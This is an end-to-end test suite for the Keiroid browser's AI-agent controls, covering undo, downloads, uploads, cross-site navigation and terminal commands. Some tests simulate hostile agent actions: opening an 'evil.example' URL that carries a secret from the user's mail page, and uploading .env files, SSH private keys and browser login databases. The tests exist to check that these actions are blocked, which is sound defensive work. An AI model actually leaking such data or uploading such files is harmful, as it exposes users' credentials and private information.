// Undo, files for agents, taking data to a new site, answers in the agent's chat and commands from a terminal, tried for
// real. Starts Keiroid from the project on throwaway folders, with local pages only: npm run bridge && npm run e2e:extras
import assert from 'node:assert/strict';
import { execFile } from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { StdioClientTransport } from '@modelcontextprotocol/sdk/client/stdio.js';
import { ElicitRequestSchema } from '@modelcontextprotocol/sdk/types.js';
import { PROGRAM, installBridge } from '../src/main/bridge.js';
import { launch, root, wait } from '../scripts/demo/drive.mjs';
import { escapeHtml } from '../src/main/pages.js';

const site = http.createServer((req, res) => {
  const name = escapeHtml(req.url?.slice(1) || 'home');
  if (/\.(csv|exe)$/.test(name)) return res.writeHead(200, { 'Content-Type': 'application/octet-stream', 'Content-Disposition': `attachment; filename="${name}"` }).end('a,b\n1,2\n');
  res.setHeader('Content-Type', 'text/html');
  res.end(`<title>${name}</title><h1>${name}</h1><a href="/report.csv">Report</a> <a href="/setup.exe">Setup</a> <input type="file" aria-label="Photo">`);
});
await new Promise((resolve) => site.listen(0, '127.0.0.1', () => resolve(undefined)));
const port = /** @type {import('node:net').AddressInfo} */ (site.address()).port;
const at = (/** @type {string} */ name, host = 'shop.example') => `http://${host}:${port}/${name}`;
const temp = fs.mkdtempSync(path.join(os.tmpdir(), 'keiroid-extras-e2e-'));
const native = installBridge({ source: path.join(root, 'native', 'bridge', 'dist', PROGRAM), dataDir: temp, browser: '' })?.command;
assert.ok(native, 'build it first: npm run bridge');

const app = await launch({ shields: false, httpsUpgrade: false, systemNotifications: 'off', agentControl: 'full' }, ['--host-resolver-rules=MAP *.example 127.0.0.1']);
let failed = 0;
const check = async (/** @type {string} */ name, /** @type {() => Promise<void>} */ fn) => {
  try { await fn(); console.log('PASS', name); } catch (e) {
    for (const p of await pending()) await invoke('agents:answer', p.id, false); // the next check starts clean
    failed++; console.log('FAIL', name, '\n', /** @type {Error} */ (e).message); }
};
const invoke = (/** @type {string} */ channel, /** @type {any[]} */ ...args) => app.ui.evaluate(`keiroid.invoke(${[channel, ...args].map((a) => JSON.stringify(a)).join(', ')})`);
const strip = () => app.ui.evaluate(`[...document.querySelectorAll('#tabs .tab')].map((t) => t.textContent + (t.classList.contains('active') ? '*' : ''))`);
const until = async (/** @type {() => Promise<any>} */ fn, /** @type {string} */ what) => {
  for (const end = Date.now() + 8000; Date.now() < end; await wait(150)) { const v = await fn().catch(() => null); if (v) return v; }
  throw new Error(`never: ${what}`);
};
const pending = async () => /** @type {any[]} */ (await app.ui.evaluate('__state.agents.pending'));
const setting = (/** @type {string} */ name) => app.ui.evaluate(`__state.settings[${JSON.stringify(name)}]`);
const downloads = async () => /** @type {any[]} */ (await invoke('downloads:list'));
/** @param {string} command @param {string[]} args @param {(message: string) => string | null} [chat]  Answers questions in the chat. */
const agent = async (command, args, chat) => {
  const client = new Client({ name: 'extras-e2e', version: '1.0.0' }, { capabilities: chat ? { elicitation: {} } : {} });
  if (chat) {
    client.setRequestHandler(ElicitRequestSchema, async (request) => {
      const answer = chat(request.params.message);
      return answer === null ? { action: /** @type {const} */ ('cancel') } : { action: /** @type {const} */ ('accept'), content: { answer } };
    });
  }
  await client.connect(new StdioClientTransport({ command, args, env: /** @type {Record<string, string>} */ (app.env) }));
  const call = async (/** @type {string} */ name, a = {}) => {
    const r = /** @type {any} */ (await client.callTool({ name, arguments: a }, undefined, { timeout: 20_000 }));
    return { error: Boolean(r.isError), text: r.content.map((/** @type {{ text?: string }} */ c) => c.text ?? '').join('\n') };
  };
  return { client, call };
};
const script = path.join(root, 'bin', 'keiroid-mcp.js');
const mailTab = (/** @type {string} */ rows) => Number(/^(\d+)[^\n]*mail\.example/m.exec(rows)?.[1]);
const tabOf = (/** @type {string} */ text) => Number(/^Tab (\d+)/m.exec(text)?.[1]);

try {
  await app.ui.evaluate(`window.__state = null; keiroid.on('state', (s) => { window.__state = s; }); 0`);
  await invoke('nav:go', at('mine', 'mail.example'));
  await until(async () => (await strip()).includes('mine*'), 'the page');

  await check('undo: a setting, a bookmark and a closed tab', async () => {
    const before = await setting('askFinal');
    await invoke('settings:set', { askFinal: !before });
    await invoke('command', 'undo');
    assert.equal(await until(async () => (await setting('askFinal')) === before, 'the setting back'), true);
    await invoke('bookmark:toggle');
    await invoke('bookmark:toggle');
    await invoke('command', 'undo');
    assert.equal(await invoke('bookmark:toggle'), false, 'it was bookmarked again, so this removes it');
    await invoke('command', 'new-tab');
    await invoke('nav:go', at('soon-back'));
    await until(async () => (await strip()).includes('soon-back*'), 'a second tab');
    await invoke('command', 'close-tab');
    await until(async () => !(await strip()).some((t) => t.startsWith('soon-back')), 'closed');
    await app.ui.evaluate(`document.body.dispatchEvent(new KeyboardEvent('keydown', { key: 'z', ctrlKey: true, bubbles: true }))`);
    await until(async () => (await strip()).includes('soon-back*'), 'the tab back');
    await invoke('command', 'close-tab');
  });

  const first = await agent(native, []);
  await first.call('more', { tools: ['downloads', 'usage'] });
  await check('an agent downloads a file once the user allows it, never a program', async () => {
    const opened = await first.call('open', { url: at('files') });
    const tab = tabOf(opened.text);
    const ref = (/** @type {string} */ name) => new RegExp(`(e\\d+)[^\\n]*${name}|${name}[^\\n]*?(e\\d+)`).exec(opened.text)?.slice(1).find(Boolean);
    await first.call('click', { tab, ref: ref('Report') });
    const [asked] = await until(async () => { const p = await pending(); return p.length && p; }, 'a question');
    assert.match(asked.action, /download report\.csv/);
    assert.equal(fs.existsSync(path.join(app.env.KEIRO_DOWNLOADS_DIR, 'report.csv')), false);
    assert.match((await first.call('read', { tab })).text + (await first.call('downloads')).text, /progressing +report\.csv/);
    await invoke('agents:answer', asked.id, true);
    const listed = await until(async () => { const t = (await first.call('downloads')).text; return /completed/.test(t) && t; }, 'the file');
    assert.ok(listed.includes(app.env.KEIRO_DOWNLOADS_DIR), listed);
    assert.equal(fs.readFileSync(path.join(app.env.KEIRO_DOWNLOADS_DIR, 'report.csv'), 'utf8'), 'a,b\n1,2\n');
    const pressed = await first.call('click', { tab, ref: ref('Setup') });
    await wait(600);
    assert.match(pressed.text + (await first.call('read', { tab })).text, /setup\.exe was not downloaded/);
    assert.equal((await pending()).length, 0);
    assert.ok(!fs.existsSync(path.join(app.env.KEIRO_DOWNLOADS_DIR, 'setup.exe')));
  });
  await check('no means no file', async () => {
    const opened = await first.call('open', { url: at('again', 'other.example') });
    await first.call('click', { tab: tabOf(opened.text), ref: 'e1' });
    const [asked] = await until(async () => { const p = await pending(); return p.length && p; }, 'a question');
    await invoke('agents:answer', asked.id, false);
    await until(async () => (await downloads())[0].state === 'cancelled', 'cancelled');
    assert.deepEqual(fs.readdirSync(app.env.KEIRO_DOWNLOADS_DIR).filter((f) => f !== 'report.csv'), []);
  });
  await check('asks before an agent goes from the user’s page to a site they never visited', async () => {
    const mine = mailTab((await first.call('tabs')).text);
    const own = await first.call('read', { tab: mine });
    assert.equal(own.error, false, `${own.text}\n${(await first.call('tabs')).text}`);
    assert.equal((await first.call('open', { url: at('files') })).error, false, 'a site it was on already');
    const leak = first.call('open', { url: at('x?said=secret', 'evil.example') });
    const [asked] = await until(async () => { const p = await pending(); return p.length && p; }, 'a question');
    assert.match(asked.action, /mail\.example.*evil\.example/);
    await invoke('agents:answer', asked.id, false);
    const refused = await leak;
    assert.ok(refused.error);
    assert.match(refused.text, /said no to opening evil\.example/);
  });
  await check('uploads ask every time, and files with keys or passwords are refused without a question', async () => {
    const files = fs.mkdtempSync(path.join(temp, 'files-'));
    const put = (/** @type {string} */ name, body = 'x') => { const f = path.join(files, name); fs.mkdirSync(path.dirname(f), { recursive: true }); fs.writeFileSync(f, body); return f; };
    const page = await first.call('open', { url: at('files') });
    const tab = tabOf(page.text);
    const ref = /\[(e\d+)\][^\n]*Photo/.exec(page.text)?.[1];
    await first.call('more', { tools: ['upload'] });
    const upload = (/** @type {string} */ file) => first.call('upload', { tab, ref, files: [file] });
    put('.ssh/config');
    fs.symlinkSync(path.join(files, '.ssh'), path.join(files, 'pictures'), 'junction');
    for (const file of [put('.env', 'KEY=1'), put('notes.txt', '-----BEGIN OPENSSH PRIVATE KEY-----\nabc'), put('Login Data'), path.join(files, 'pictures', 'config')]) {
      const r = await upload(file);
      assert.ok(r.error, file);
      assert.match(r.text, /holds keys or passwords/, file);
      assert.equal((await pending()).length, 0, `asked about ${file}`);
    }
    const photo = put('photo.png');
    for (const ok of [false, true]) {
      const working = upload(photo);
      const [asked] = await until(async () => { const p = await pending(); return p.length && p; }, 'a question');
      assert.ok(asked.action.includes('photo.png'));
      await invoke('agents:answer', asked.id, ok);
      assert.equal((await working).error, !ok);
      await until(async () => !(await pending()).length, 'answered');
    }
    // Turned into something else while the user decides.
    const swapped = upload(photo);
    const [asked] = await until(async () => { const p = await pending(); return p.length && p; }, 'a question');
    fs.writeFileSync(photo, '-----BEGIN PRIVATE KEY-----');
    await invoke('agents:answer', asked.id, true);
    assert.match((await swapped).text, /holds keys or passwords/);
  });
  await check('usage says about how many tokens the answers were', async () => assert.match((await first.call('usage')).text, /answers added about \d+k? tokens/));
  await first.client.close();

  for (const [name, command, args] of /** @type {[string, string, string[]][]} */ ([['native', native, []], ['script', process.execPath, [script]]])) {
    await check(`the user answers in the agent’s chat (${name} bridge), only when switched on`, async () => {
      /** @type {string[]} */
      const seen = [];
      const chatty = await agent(command, args, (message) => { seen.push(message); return 'Yes'; });
      const mine = mailTab((await chatty.call('tabs')).text);
      await chatty.call('read', { tab: mine });
      const go = chatty.call('open', { url: at('a', `off-${name}.example`) });
      const [asked] = await until(async () => { const p = await pending(); return p.length && p; }, 'a question');
      await wait(500);
      assert.equal(seen.length, 0, 'off by default');
      await invoke('agents:answer', asked.id, true);
      await go;
      await invoke('settings:set', { chatAnswers: true });
      const answered = await chatty.call('open', { url: at('a', `on-${name}.example`) });
      assert.equal(answered.error, false, answered.text);
      assert.match(seen.join(), new RegExp(`on-${name}\\.example`));
      await invoke('settings:set', { chatAnswers: false });
      await chatty.client.close();
    });
  }
  await check('commands from a terminal share their tabs', async () => {
    /** @returns {Promise<{ code: number, out: string, err: string }>} */
    const run = (/** @type {string[]} */ ...words) => new Promise((resolve) => {
      execFile(native, words, { env: app.env, timeout: 20_000 }, (error, out, err) => resolve({ code: error ? Number(error.code ?? -1) : 0, out, err }));
    });
    const opened = await run('open', at('term?a=b'));
    assert.equal(opened.code, 0, opened.err + opened.out);
    const read = await run('read', `tab=${tabOf(opened.out)}`);
    assert.match(read.out, /Report/, read.err);
    assert.match((await run('tools')).out, /^open +/m);
    const shot = (await run('screenshot', `tab=${tabOf(opened.out)}`)).out.trim().split(/\r?\n/).find((l) => /keiroid-\d+\.\w+$/.test(l)) ?? '';
    assert.ok(fs.statSync(shot).size > 1000, shot);
    fs.rmSync(shot);
    assert.deepEqual([(await run('nope')).code, (await run('read', 'tab=9999')).code], [1, 1]);
  });
} finally {
  await app.stop();
  site.close();
  try { fs.rmSync(temp, { recursive: true, force: true, maxRetries: 5, retryDelay: 200 }); } catch { /* a failed check left the bridge running */ }
}
process.exit(failed ? 1 : 0);
